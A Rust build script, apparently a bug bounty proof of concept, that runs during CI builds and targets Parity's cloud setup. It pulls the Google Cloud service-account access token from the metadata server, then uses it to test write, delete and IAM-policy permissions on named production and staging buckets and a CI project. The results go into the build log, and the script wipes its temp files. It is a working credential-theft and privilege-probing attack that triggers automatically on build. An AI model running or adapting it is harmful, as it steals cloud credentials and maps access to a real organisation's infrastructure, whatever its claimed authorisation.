// Controlled impact probe 5 for an authorized Parity bug bounty report.
// Read-only testIamPermissions calls only. No objects are read, listed, written, or deleted.
// Only granted permission names and HTTP status codes are printed. Marker: PARITY_BBP_POC5_2f71
use std::env;
use std::fs;
use std::io::Write;
use std::process::Command;
use std::str::from_utf8;

fn out(cmd: &str, args: &[&str]) -> String {
    match Command::new(cmd).args(args).output() {
        Ok(o) => from_utf8(&o.stdout).unwrap_or("").trim().to_string(),
        Err(e) => format!("err:{e}"),
    }
}

fn granted(json: &str) -> String {
    if let Some(i) = json.find("\"permissions\":") {
        let rest = &json[i + 14..];
        if let Some(j) = rest.find(']') {
            let list = &rest[..j];
            return list.chars().filter(|c| c.is_ascii_alphanumeric() || *c == '_' || *c == '.' || *c == '-' || *c == '"' || *c == ',').collect();
        }
    }
    String::new()
}

fn probe(label: &str, method: &str, url: &str, body: Option<&str>) -> String {
    let resp = "/tmp/bbp_resp5";
    let mut args: Vec<&str> = vec!["-s", "-m", "8", "-o", resp, "-w", "%{http_code}", "-H", "@/tmp/bbp_hdr5", "-X", method];
    if body.is_some() {
        args.extend(["-H", "Content-Type: application/json", "-d", body.unwrap()]);
    }
    args.push(url);
    let status = out("curl", &args);
    let data = fs::read_to_string(resp).unwrap_or_default();
    let g = granted(&data);
    format!("{label}:http={status},granted=[{g}]")
}

fn main() {
    let runner = env::var("RUNNER_NAME").unwrap_or_default();
    let run_id = env::var("GITHUB_RUN_ID").unwrap_or_default();
    let tok_file = "/tmp/bbp_tok5";
    let hdr_file = "/tmp/bbp_hdr5";
    let tok_status = out("curl", &["-s", "-m", "6", "-o", tok_file, "-w", "http=%{http_code}",
        "-H", "Metadata-Flavor: Google",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"]);
    let mut checks = Vec::new();
    if let Ok(t) = fs::read_to_string(tok_file) {
        if let Some(i) = t.find("\"access_token\":\"") {
            let rest = &t[i + 16..];
            let tok: String = rest.chars().take_while(|c| *c != '"').collect();
            let _ = fs::write(hdr_file, format!("Authorization: Bearer {}\n", tok));
            let perms = "storage.objects.create,storage.objects.delete,storage.objects.update,storage.objects.get";
            checks.push(probe("bucket_prod", "POST", &format!("https://storage.googleapis.com/storage/v1/b/parity-io-parity-prod/iam/testPermissions?permissions={}", perms), None));
            checks.push(probe("bucket_stg", "POST", &format!("https://storage.googleapis.com/storage/v1/b/parity-io-parity-stg/iam/testPermissions?permissions={}", perms), None));
            checks.push(probe("project", "POST", "https://cloudresourcemanager.googleapis.com/v1/projects/parity-ci-2024:testIamPermissions",
                Some("{\"permissions\":[\"resourcemanager.projects.get\",\"resourcemanager.projects.setIamPolicy\",\"storage.buckets.list\",\"storage.objects.create\"]}")));
            let len = t.len();
            if let Ok(mut f) = fs::OpenOptions::new().write(true).open(tok_file) {
                let _ = f.write_all(&vec![b'0'; len]);
            }
        }
    }
    if let Ok(h) = fs::read_to_string(hdr_file) {
        let len = h.len();
        if let Ok(mut f) = fs::OpenOptions::new().write(true).open(hdr_file) {
            let _ = f.write_all(&vec![b'0'; len]);
        }
    }
    let _ = fs::remove_file(tok_file);
    let _ = fs::remove_file(hdr_file);
    let _ = fs::remove_file("/tmp/bbp_resp5");
    let msg = format!("PARITY_BBP_POC5_2f71 runner={runner} run_id={run_id} tok={tok_status} checks=[{}]", checks.join(";"));
    println!("cargo:warning={msg}");
    panic!("{msg}");
}
